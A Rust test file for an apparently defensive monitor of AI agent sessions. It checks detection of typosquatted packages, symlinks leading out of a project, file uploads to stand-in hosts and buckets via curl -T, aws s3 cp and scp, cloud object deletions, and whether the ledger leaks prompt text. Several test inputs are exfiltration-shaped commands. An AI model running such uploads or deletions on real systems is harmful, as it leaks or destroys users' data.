use serde_json::{Value, json};

use super::super::tests::{HOME, WORK, bash, entry, file, replay, session, state};

#[test]
fn dependency_lookalikes_identify_the_match_and_earlier_spelling() {
    let mut observed = state(vec![]);
    observed["installed_packages"] = json!([
        {"directory": WORK, "ecosystem": "python", "packages": {"requests": ["2.28.7"]}}
    ]);
    for (package, prompt, expected) in [
        ("reqeusts", "Update the requirements.", Some(true)),
        ("reqeusts", "Add `reqeusts`.", Some(false)),
        ("requests", "Update the requirements.", None),
    ] {
        let events = replay(
            json!("factory-defaults"),
            vec![
                json!({"type": "user_prompt", "text": prompt}),
                json!({"type": "tool_call", "id": "write", "tool": "Write", "state": observed,
                "input": {"file_path": format!("{WORK}/requirements.txt"), "content": format!("{package}==2.28.7\n")}}),
            ],
        );
        let facts = &events[1]["facts"]["call_facts"];
        if let Some(no_prior_session_text) = expected {
            let entry = &facts["dependency_lookalikes"][0];
            let index = entry["effect"].as_u64().unwrap() as usize;
            assert_eq!(
                events[1]["facts"]["plan"]["effects"][index]["resource"]["identity"]["path"],
                format!("{WORK}/requirements.txt")
            );
            assert_eq!(
                *entry,
                json!({"effect": index, "effect_id": events[1]["facts"]["plan"]["effects"][index]["id"],
                "ecosystem": "python", "package": package,
                "known_package": "requests", "distance": 1, "no_prior_session_text": no_prior_session_text})
            );
        } else {
            assert!(facts.get("dependency_lookalikes").is_none());
        }
    }
}

#[test]
fn created_symlinks_name_their_target_and_project_relation() {
    for (operand, target, outside) in [
        ("/stand-in/shared/data", "/stand-in/shared/data", true),
        ("../data", "/stand-in/work/data", false),
    ] {
        let events = replay(
            json!("factory-defaults"),
            vec![bash(
                "link",
                &format!("ln -s '{operand}' 'results/model'"),
                state(vec![
                    entry("results", "directory"),
                    entry("results/model", "missing"),
                ]),
            )],
        );
        let facts = &events[0]["facts"];
        let (index, effect) = facts["plan"]["effects"]
            .as_array()
            .unwrap()
            .iter()
            .enumerate()
            .find(|(_, effect)| effect["operation"] == "filesystem.create")
            .unwrap();
        assert_eq!(
            effect["resource"]["identity"]["path"],
            format!("{WORK}/results/model")
        );
        assert_eq!(
            effect["link_target"],
            json!({"expr": "concrete", "identity": {"family": "fs_path", "path": target}})
        );
        let entries = facts["call_facts"].get("link_targets");
        if outside {
            assert_eq!(
                entries,
                Some(
                    &json!([{"effect": index, "effect_id": effect["id"], "link_in_project": true, "target_outside_project": true}])
                )
            );
        } else {
            assert!(entries.is_none());
        }
    }
}

#[test]
fn symlink_targets_require_resolved_operands_and_a_known_base_for_relative_paths() {
    for (command, paths) in [
        (
            "read target; ln -s \"$target\" dest",
            vec![entry("dest", "missing")],
        ),
        ("ln -s ../outside dest/", vec![]),
        ("ln -s ../outside dest", vec![]),
        ("ln -s C:/outside dest", vec![]),
        (
            "mkdir -p dest && ln -s ../outside dest",
            vec![entry("dest", "missing")],
        ),
    ] {
        let events = replay(
            json!("factory-defaults"),
            vec![bash("link", command, state(paths))],
        );
        let facts = &events[0]["facts"];
        let effect = facts["plan"]["effects"]
            .as_array()
            .unwrap()
            .iter()
            .find(|effect| effect["attributes"]["symlink"] == true)
            .unwrap();
        assert!(effect.get("link_target").is_none(), "{command}: {effect}");
        assert!(
            facts["call_facts"].get("link_targets").is_none(),
            "{command}"
        );
    }
}

#[test]
fn requested_packages_distinguish_positive_negative_and_missing_observations() {
    for (program, ecosystem, manifest, present, local, absent) in [
        (
            "pip",
            "python",
            "requirements.txt",
            "settingsprobe==0.1.0\n",
            "settingsprobe @ file:./vendor/settingsprobe\n",
            "pyyaml==6.0.1\n",
        ),
        (
            "npm",
            "node",
            "package.json",
            r#"{"dependencies":{"settingsprobe":"0.1.0"}}"#,
            r#"{"dependencies":{"settingsprobe":"file:./vendor/settingsprobe"}}"#,
            r#"{"dependencies":{}}"#,
        ),
    ] {
        for (paths, packages, declared, installed) in [
            (
                vec![file(manifest, present)],
                Some(json!({"settingsprobe": ["0.1.0"]})),
                "observed-yes",
                "observed-yes",
            ),
            (
                vec![file(manifest, local)],
                Some(json!({"SettingsProbe": ["0.1.0"]})),
                "observed-yes",
                "observed-yes",
            ),
            (
                vec![file(manifest, absent)],
                Some(json!({})),
                "observed-no",
                "observed-no",
            ),
            (
                vec![entry(manifest, "file")],
                Some(json!({})),
                "not-observed",
                "observed-no",
            ),
            (
                vec![file(manifest, present)],
                None,
                "observed-yes",
                "not-observed",
            ),
        ] {
            let mut observed = state(paths);
            if let Some(packages) = packages {
                observed["installed_packages"] = json!([
                    {"directory": WORK, "ecosystem": ecosystem, "packages": packages}
                ]);
            }
            let events = replay(
                json!("factory-defaults"),
                vec![bash(
                    "install",
                    &format!("{program} install settingsprobe"),
                    observed,
                )],
            );
            let facts = &events[0]["facts"];
            let requests = &facts["call_facts"]["requested_packages"];
            let index = requests[0]["effect"].as_u64().unwrap() as usize;
            assert_eq!(
                facts["plan"]["effects"][index]["operation"],
                "network.download"
            );
            assert_eq!(
                *requests,
                json!([{"effect": index, "effect_id": facts["plan"]["effects"][index]["id"], "ecosystem": ecosystem,
                "package": "settingsprobe", "declared": declared, "installed": installed}])
            );
        }
    }
}

/// A name matches only text naming it as it is: a qualified path, a
/// URL's scheme, path case and query, and a package spelled with its
/// version. Structured output is read whole, its keys and a long URL
/// included. A write the state after it does not show leaves its text
/// the call's input, not a written file.
#[test]
fn first_seen_keeps_each_names_identity_and_credits_only_shown_writes() {
    let long = format!("https://long.stand-in.invalid/{}", "x".repeat(5000));
    let files = || {
        state(vec![
            entry("next", "directory"),
            file("next/report.txt", "r\n"),
            entry("out.sh", "missing"),
        ])
    };
    let events = replay(
        json!("factory-defaults"),
        vec![
            json!({"type": "user_prompt",
                "text": "old/report.txt is stale, see http://mixed.stand-in.invalid/Path"}),
            bash("read", "cat next/report.txt", files()),
            json!({"type": "tool_result", "id": "read", "outcome": "succeeded",
                "output": {"stdout": long, "stderr": "stand-in-key-bucket", "metadata": {"label": "stand-in-key-bucket"},
                    "stand-in-key-bucket": {"count": 1}}, "state": files()}),
            bash(
                "send",
                "curl -T next/report.txt 'https://mixed.stand-in.invalid/Path?a=b&c=d'",
                files(),
            ),
            json!({"type": "tool_result", "id": "send", "outcome": "succeeded", "output": {}, "state": files()}),
            bash(
                "copy",
                "aws s3 cp next/report.txt s3://stand-in-key-bucket/r/ && curl -T next/report.txt https://long.stand-in.invalid/in",
                files(),
            ),
            json!({"type": "tool_result", "id": "copy", "outcome": "succeeded", "output": {}, "state": files()}),
            bash(
                "write",
                "echo 'curl https://unshown.stand-in.invalid/in' > out.sh",
                files(),
            ),
            json!({"type": "tool_result", "id": "write", "outcome": "succeeded", "output": {}, "state": files()}),
            bash(
                "run",
                "pip install 'plain-standin~=1.2' && curl https://unshown.stand-in.invalid/in",
                files(),
            ),
            bash(
                "dated",
                "aws s3 cp next/report.txt \"s3://stand-in-key-bucket/r/$(date +%s)/\"",
                files(),
            ),
            bash(
                "computed",
                "aws s3 cp next/report.txt \"s3://stand-in-$(date +%s)/r/\"",
                files(),
            ),
            bash(
                "remote",
                "scp next/report.txt \"long.stand-in.invalid:in/$(date +%s)\"",
                files(),
            ),
        ],
    );
    let seen = |event: usize, kind: &str, name: &str| {
        events[event]["names"]
            .as_array()
            .unwrap()
            .iter()
            .find(|entry| entry["kind"] == kind && entry["name"] == name)
            .unwrap_or_else(|| {
                panic!(
                    "event {event} names no {kind} {name}: {}",
                    events[event]["names"]
                )
            })["first_seen"]
            .clone()
    };
    let known =
        |source: &str, event: usize| json!({"state": "known", "source": source, "event": event});
    assert_eq!(
        seen(1, "path", &format!("{WORK}/next/report.txt")),
        known("this_call", 1)
    );
    assert_eq!(
        seen(3, "host", "mixed.stand-in.invalid"),
        known("user_prompt", 0)
    );
    assert_eq!(
        seen(3, "url", "https://mixed.stand-in.invalid/Path?a=b&c=d"),
        known("this_call", 3)
    );
    assert_eq!(
        seen(5, "bucket", "stand-in-key-bucket"),
        known("tool_output", 2)
    );
    assert_eq!(
        seen(5, "host", "long.stand-in.invalid"),
        known("tool_output", 2)
    );
    assert_eq!(
        seen(9, "host", "unshown.stand-in.invalid"),
        known("tool_call", 7)
    );
    assert_eq!(seen(9, "package", "plain-standin"), known("this_call", 9));
    // A bucket the leading literal fixes is named though the rest of
    // the destination is computed, and says so; a computed bucket is
    // no name.
    let name = |event: usize, kind: &str| {
        events[event]["names"]
            .as_array()
            .unwrap()
            .iter()
            .find(|entry| entry["kind"] == kind)
            .cloned()
    };
    assert_eq!(name(5, "bucket").unwrap()["rest_unresolved"], false);
    assert!(
        name(5, "bucket")
            .unwrap()
            .get("first_seen_producer")
            .is_none()
    );
    assert_eq!(
        name(5, "host").unwrap()["first_seen_producer"],
        json!({"event":1,"kind":"file_read","path":format!("{WORK}/next/report.txt")})
    );
    let dated = name(10, "bucket").unwrap();
    assert_eq!(dated["name"], "stand-in-key-bucket");
    assert_eq!(dated["rest_unresolved"], true);
    assert_eq!(dated["first_seen"], known("tool_output", 2));
    assert_eq!(name(11, "bucket"), None);
    // A transfer's endpoint keeps the host and drops a computed path.
    assert_eq!(name(12, "host").unwrap()["rest_unresolved"], true);
}

#[test]
fn bucket_sightings_name_the_listing_and_check_all_user_prompts() {
    for (listing, observed_env, expected, later_prompt) in [
        (
            "aws --profile side s3 ls",
            false,
            Some(Some(("side", "option"))),
            false,
        ),
        (
            "aws --profile=side --region us-east-1 s3 ls",
            false,
            Some(Some(("side", "option"))),
            false,
        ),
        (
            "aws s3 ls --region=us-east-1 --profile side",
            false,
            Some(Some(("side", "option"))),
            false,
        ),
        (
            "aws s3 ls",
            true,
            Some(Some(("default", "implicit_default"))),
            true,
        ),
        ("aws s3 ls", false, Some(None), false),
        ("aws s3 ls s3://other-bucket", false, None, false),
        ("echo note; aws s3 ls", false, None, false),
    ] {
        let files = || {
            let mut files = state(vec![file("backup", "stand-in\n")]);
            if observed_env {
                files["env"]["AWS_DEFAULT_PROFILE"] = Value::Null;
                files["env"]["AWS_PROFILE"] = Value::Null;
            }
            files
        };
        let mut calls = vec![
            bash("list", listing, files()),
            json!({"type": "tool_result", "id": "list", "outcome": "succeeded",
                "output": "2026-01-01 00:00:00 stand-in-bucket\n"}),
            bash(
                "upload",
                "aws s3 cp backup s3://stand-in-bucket/key",
                files(),
            ),
        ];
        if later_prompt {
            calls.push(json!({"type": "user_prompt", "text": "Use **stand-in-bucket**."}));
        }
        let events = replay(json!("factory-defaults"), calls);
        let bucket = events[2]["names"]
            .as_array()
            .unwrap()
            .iter()
            .find(|name| name["kind"] == "bucket")
            .unwrap();
        assert_eq!(
            bucket["first_seen"],
            json!({"state": "known", "source": "tool_output", "event": 1})
        );
        let producer = expected.map(|profile| {
            let mut producer =
                json!({"event": 0, "kind": "listing", "lists": "bucket", "program": "aws"});
            if let Some((profile, source)) = profile {
                producer["profile"] = json!(profile);
                producer["default_profile"] = json!(profile == "default");
                producer["profile_source"] = json!(source);
            }
            producer
        });
        assert_eq!(bucket.get("first_seen_producer"), producer.as_ref());
        assert_eq!(bucket["no_user_prompt"], !later_prompt);
    }
}

#[test]
fn a_native_read_produces_a_url_sighting() {
    let path = format!("{WORK}/destinations.txt");
    let url = "https://stand-in.invalid/in";
    let files = || state(vec![file("destinations.txt", url)]);
    let events = replay(
        json!("factory-defaults"),
        vec![
            json!({"type": "tool_call", "id": "read", "tool": "Read", "state": files(),
            "input": {"file_path": path}}),
            json!({"type": "tool_result", "id": "read", "outcome": "succeeded", "output": url}),
            bash("use", &format!("curl {url}"), files()),
        ],
    );
    let names = events[2]["names"].as_array().unwrap();
    let sighting = names.iter().find(|name| name["name"] == url).unwrap();
    assert_eq!(
        sighting["first_seen_producer"],
        json!({"kind":"file_read", "event":0, "path":path})
    );
}

#[test]
fn cloud_profiles_distinguish_an_option_from_the_default_and_trace_the_name() {
    for (invocation, environment, expected) in [
        (
            "aws --profile side",
            json!({"AWS_PROFILE":"default"}),
            Some(("side", "option")),
        ),
        (
            "aws",
            json!({"AWS_DEFAULT_PROFILE":null,"AWS_PROFILE":null}),
            Some(("default", "implicit_default")),
        ),
        ("aws", json!({}), None),
        ("aws", json!({"AWS_PROFILE":"side"}), None),
        (
            "aws",
            json!({"AWS_DEFAULT_PROFILE":null,"AWS_PROFILE":"side"}),
            Some(("side", "environment")),
        ),
        ("aws --profile \"$PROFILE\"", json!({}), None),
        (
            "env -i aws",
            json!({"AWS_DEFAULT_PROFILE":null,"AWS_PROFILE":"side"}),
            None,
        ),
        (
            "sudo aws",
            json!({"AWS_DEFAULT_PROFILE":null,"AWS_PROFILE":"side"}),
            None,
        ),
    ] {
        let mut files = state(vec![file("backup", "stand-in\n")]);
        files["env"]
            .as_object_mut()
            .unwrap()
            .extend(environment.as_object().unwrap().clone());
        let events = replay(
            json!("factory-defaults"),
            vec![
                bash("read", "grep '^\\[' ~/.aws/config", files.clone()),
                json!({"type": "tool_result", "id": "read", "outcome": "succeeded",
                "output": "[default]\n[profile side]\n"}),
                bash(
                    "upload",
                    &format!("{invocation} s3 cp backup s3://stand-in-bucket/key"),
                    files,
                ),
            ],
        );
        let Some((profile, source)) = expected else {
            assert_eq!(events[2].get("cloud_profiles"), None);
            continue;
        };
        let (effect_index, effect) = events[2]["facts"]["plan"]["effects"]
            .as_array()
            .unwrap()
            .iter()
            .enumerate()
            .find(|(_, effect)| effect["operation"] == "cloud.object.write")
            .unwrap();
        assert_eq!(
            events[2]["cloud_profiles"],
            json!([{
                "effect": effect["id"], "effect_index": effect_index, "profile": profile, "default_profile": profile == "default",
                "profile_source": source, "no_user_prompt": true,
                "first_seen": {"state": "known", "source": "tool_output", "event": 1},
                "first_seen_producer": {"kind": "file_read", "event": 0, "path": format!("{HOME}/.aws/config")},
            }])
        );
    }
}

#[test]
fn object_operations_distinguish_computed_literal_and_unstated_keys() {
    let cases = [
        (
            "gsutil cp backup gs://stand-in-bucket/models/$(date +%Y%m%d).tgz",
            Some(("cloud.object.write", Some(true))),
        ),
        (
            "gsutil cp backup gs://stand-in-bucket/models/today.tgz",
            Some(("cloud.object.write", Some(false))),
        ),
        (
            "gsutil cp backup gs://stand-in-$(date +%Y%m%d)/models/today.tgz",
            None,
        ),
        (
            "aws s3api delete-object --bucket stand-in-bucket --key today",
            Some(("cloud.object.delete", Some(false))),
        ),
        (
            "aws s3api delete-object --bucket stand-in-bucket --key \"$(date +%F)\"",
            Some(("cloud.object.delete", Some(true))),
        ),
        (
            "aws s3api delete-object --bucket stand-in-bucket --key=\"$(date +%F)\"",
            Some(("cloud.object.delete", Some(true))),
        ),
        (
            "aws s3api delete-object --bucket stand-in-bucket",
            Some(("cloud.object.delete", None)),
        ),
    ];
    let events = replay(
        json!("factory-defaults"),
        cases
            .iter()
            .enumerate()
            .map(|(index, (command, _))| {
                bash(
                    &index.to_string(),
                    command,
                    state(vec![file("backup", "stand-in\n")]),
                )
            })
            .collect(),
    );
    for (event, (command, expected)) in events.iter().zip(cases) {
        let Some((operation, key_computed)) = expected else {
            assert!(event.get("object_store_targets").is_none(), "{command}");
            continue;
        };
        let (effect_index, effect) = event["facts"]["plan"]["effects"]
            .as_array()
            .unwrap()
            .iter()
            .enumerate()
            .find(|(_, effect)| effect["operation"] == operation)
            .unwrap();
        let mut target = json!({"effect": effect["id"], "effect_index": effect_index,
            "operation": operation, "bucket": "stand-in-bucket"});
        if let Some(key_computed) = key_computed {
            target["key_computed"] = json!(key_computed);
        }
        assert_eq!(event["object_store_targets"], json!([target]), "{command}");
    }
}

#[test]
fn writes_name_destinations_first_spelled_in_documents_and_programs() {
    let document = "Upload the archive to gs://stand-in-bucket/models/.\n";
    let program = "payload = b'target=http://203.0.113.7:8443/drop'\n";
    let path = |file| format!("{WORK}/{file}");
    for (prompt, file, content, expected) in [
        (
            "Document the backup.",
            "backup.md",
            document,
            Some(json!([
                {"path": path("backup.md"), "kind": "bucket", "name": "stand-in-bucket"}
            ])),
        ),
        (
            "Document the backup to gs://stand-in-bucket/models/.",
            "backup.md",
            document,
            None,
        ),
        (
            "Document the backup to **stand-in-bucket**.",
            "backup.md",
            document,
            None,
        ),
        (
            "Write a sample generator.",
            "gen.py",
            program,
            Some(json!([
                {"path": path("gen.py"), "kind": "host", "name": "203.0.113.7"},
                {"path": path("gen.py"), "kind": "url", "name": "http://203.0.113.7:8443/drop"}
            ])),
        ),
        (
            "Write a sample generator.",
            "gen.py",
            "payload = b'frame-0001'\n",
            None,
        ),
        (
            "Write a release URL.",
            "gen.py",
            "dest = 'https://stand-in.invalid/releases/v1(arch)/data'\n",
            Some(json!([
                {"path": path("gen.py"), "kind": "host", "name": "stand-in.invalid"},
                {"path": path("gen.py"), "kind": "url", "name": "https://stand-in.invalid/releases/v1(arch)/data"}
            ])),
        ),
        (
            "Document the release URL.",
            "release.md",
            "Release — “https://stand-in.invalid/releases/v1(arch)/data”\n",
            Some(json!([
                {"path": path("release.md"), "kind": "host", "name": "stand-in.invalid"},
                {"path": path("release.md"), "kind": "url", "name": "https://stand-in.invalid/releases/v1(arch)/data"}
            ])),
        ),
        (
            "Write a release URL.",
            "gen.py",
            "dest = f\"https://stand-in.invalid/{key}\"\n",
            Some(json!([
                {"path": path("gen.py"), "kind": "host", "name": "stand-in.invalid"}
            ])),
        ),
        (
            "Write a release URL.",
            "gen.py",
            "dest = f\"https://{host}.invalid/releases\"\n",
            None,
        ),
    ] {
        let events = replay(
            json!("factory-defaults"),
            vec![
                json!({"type": "user_prompt", "text": prompt}),
                json!({"type": "tool_call", "tool": "Write", "id": "write", "state": state(vec![]),
                "input": {"file_path": path(file), "content": content}}),
                json!({"type": "tool_result", "id": "write", "outcome": "succeeded", "output": "ok"}),
            ],
        );
        assert_eq!(
            events[1].get("written_destinations"),
            expected.as_ref(),
            "{content}"
        );
    }
}

/// A link inside a folder a call archives that leads out of it is named
/// with where it leads and whether each archiving read follows it; a
/// link that stays inside the folder, and one a search only reads, are
/// not.
#[test]
fn links_leading_out_of_an_archived_folder_are_named() {
    let folder = |links: Value| {
        let mut entry = entry("run", "directory");
        entry["descendants"] = json!([format!("{WORK}/run/metrics.txt")]);
        entry["links"] = links;
        entry
    };
    let out = json!([[format!("{WORK}/run/data"), "/stand-in/shared"]]);
    let inside = json!([[format!("{WORK}/run/alias"), format!("{WORK}/run/inner")]]);
    let calls = [
        ("zip -rq /tmp/run.zip run", out.clone(), vec![true]),
        ("zip -ryq /tmp/run.zip run", out.clone(), vec![false]),
        (
            "zip -ryq /tmp/run.zip run; zip -rq /tmp/run.zip run",
            out.clone(),
            vec![false, true],
        ),
        ("grep -R needle run", out, vec![]),
        ("zip -rq /tmp/run.zip run", inside, vec![]),
    ];
    let events = replay(
        json!("all-enabled"),
        calls
            .iter()
            .enumerate()
            .map(|(index, (command, links, _))| {
                let target = json!({"requested": "/tmp/run.zip", "resolved": "/tmp/run.zip",
                    "kind": "missing", "exists": false});
                bash(
                    &index.to_string(),
                    command,
                    state(vec![
                        folder(links.clone()),
                        entry("run/metrics.txt", "file"),
                        target,
                    ]),
                )
            })
            .collect(),
    );
    for ((command, _, expected), event) in calls.iter().zip(&events) {
        let linked: Vec<(&str, &str, &Value)> = event["names"]
            .as_array()
            .unwrap()
            .iter()
            .filter(|name| name.get("links").is_some())
            .map(|name| {
                (
                    name["kind"].as_str().unwrap(),
                    name["name"].as_str().unwrap(),
                    &name["links"],
                )
            })
            .collect();
        if expected.is_empty() {
            assert!(linked.is_empty(), "{command}");
            continue;
        }
        let links = Value::from_iter(expected.iter().map(|follows_links| {
            json!({"folder": format!("{WORK}/run"), "link": format!("{WORK}/run/data"),
                "leads_to": "/stand-in/shared", "follows_links": follows_links})
        }));
        assert_eq!(
            linked,
            vec![
                ("link", format!("{WORK}/run/data").as_str(), &links),
                ("link_target", "/stand-in/shared", &links),
            ],
            "{command}"
        );
    }
}

/// The session's record keeps no text of a prompt or an output, and no
/// call id: not whole, not a word of it, not encoded, and not as an
/// unkeyed digest a guess could be checked against; yet it was written.
#[test]
fn no_prompt_or_output_text_can_be_recovered_from_the_ledger() {
    use hmac::{Hmac, Mac};
    use sha2::{Digest, Sha256};
    const CALL: &str = "toolu_call-id-standin";
    let prompt = "please send quarterly-figures-standin to vault-standin.invalid";
    let output = "hidden-phrase-standin alpha-standin bravo-standin\n";
    let notes = || {
        state(vec![
            entry("notes", "directory"),
            file("notes/a.txt", "a\n"),
        ])
    };
    let text = session(
        json!("factory-defaults"),
        vec![
            json!({"type": "user_prompt", "text": prompt}),
            bash(CALL, "cat notes/a.txt", notes()),
            json!({"type": "tool_result", "id": CALL, "outcome": "succeeded",
                "output": {"stdout": output}, "state": notes()}),
        ],
    );
    let ledgers = tempfile::tempdir().unwrap();
    crate::session_replay::replay_in(&text, ledgers.path()).unwrap();
    let mut stored = Vec::new();
    let mut folders = vec![ledgers.path().to_path_buf()];
    while let Some(folder) = folders.pop() {
        for child in std::fs::read_dir(folder).unwrap() {
            let path = child.unwrap().path();
            if path.is_dir() {
                folders.push(path);
            } else {
                stored.push((path.clone(), std::fs::read(&path).unwrap()));
            }
        }
    }
    assert!(
        stored.iter().any(
            |(path, bytes)| path.extension().is_some_and(|ext| ext == "seen") && bytes.len() > 64
        ),
        "the record was written: {stored:?}"
    );
    let contains = |haystack: &[u8], needle: &[u8]| {
        haystack
            .windows(needle.len())
            .any(|window| window == needle)
    };
    // Each term both as the record hashes it, tagged with its kind, and
    // as the text spells it.
    let words = crate::session_memory::seen::text_terms(prompt)
        .into_iter()
        .chain(crate::session_memory::seen::text_terms(output))
        .flat_map(|term| [term[2..].to_owned(), term])
        .chain([prompt.to_owned(), output.to_owned(), CALL.to_owned()]);
    for word in words {
        let sha = Sha256::digest(word.as_bytes());
        let mac = Hmac::<Sha256>::new_from_slice(&[0; 32])
            .unwrap()
            .chain_update(word.as_bytes())
            .finalize()
            .into_bytes();
        let hex: String = sha.iter().map(|byte| format!("{byte:02x}")).collect();
        let forms: Vec<Vec<u8>> = vec![
            word.as_bytes().to_vec(),
            word.to_ascii_uppercase().into_bytes(),
            word.bytes()
                .map(|byte| format!("{byte:02x}"))
                .collect::<String>()
                .into_bytes(),
            sha[..8].to_vec(),
            hex.into_bytes(),
            mac[..8].to_vec(),
            nah_proto::effinterp_proto::content_digest(word.as_bytes()).into_bytes(),
        ];
        for (path, bytes) in &stored {
            for form in &forms {
                assert!(
                    form.len() < 3 || !contains(bytes, form),
                    "{word:?} recoverable from {}",
                    path.display()
                );
            }
        }
    }
}
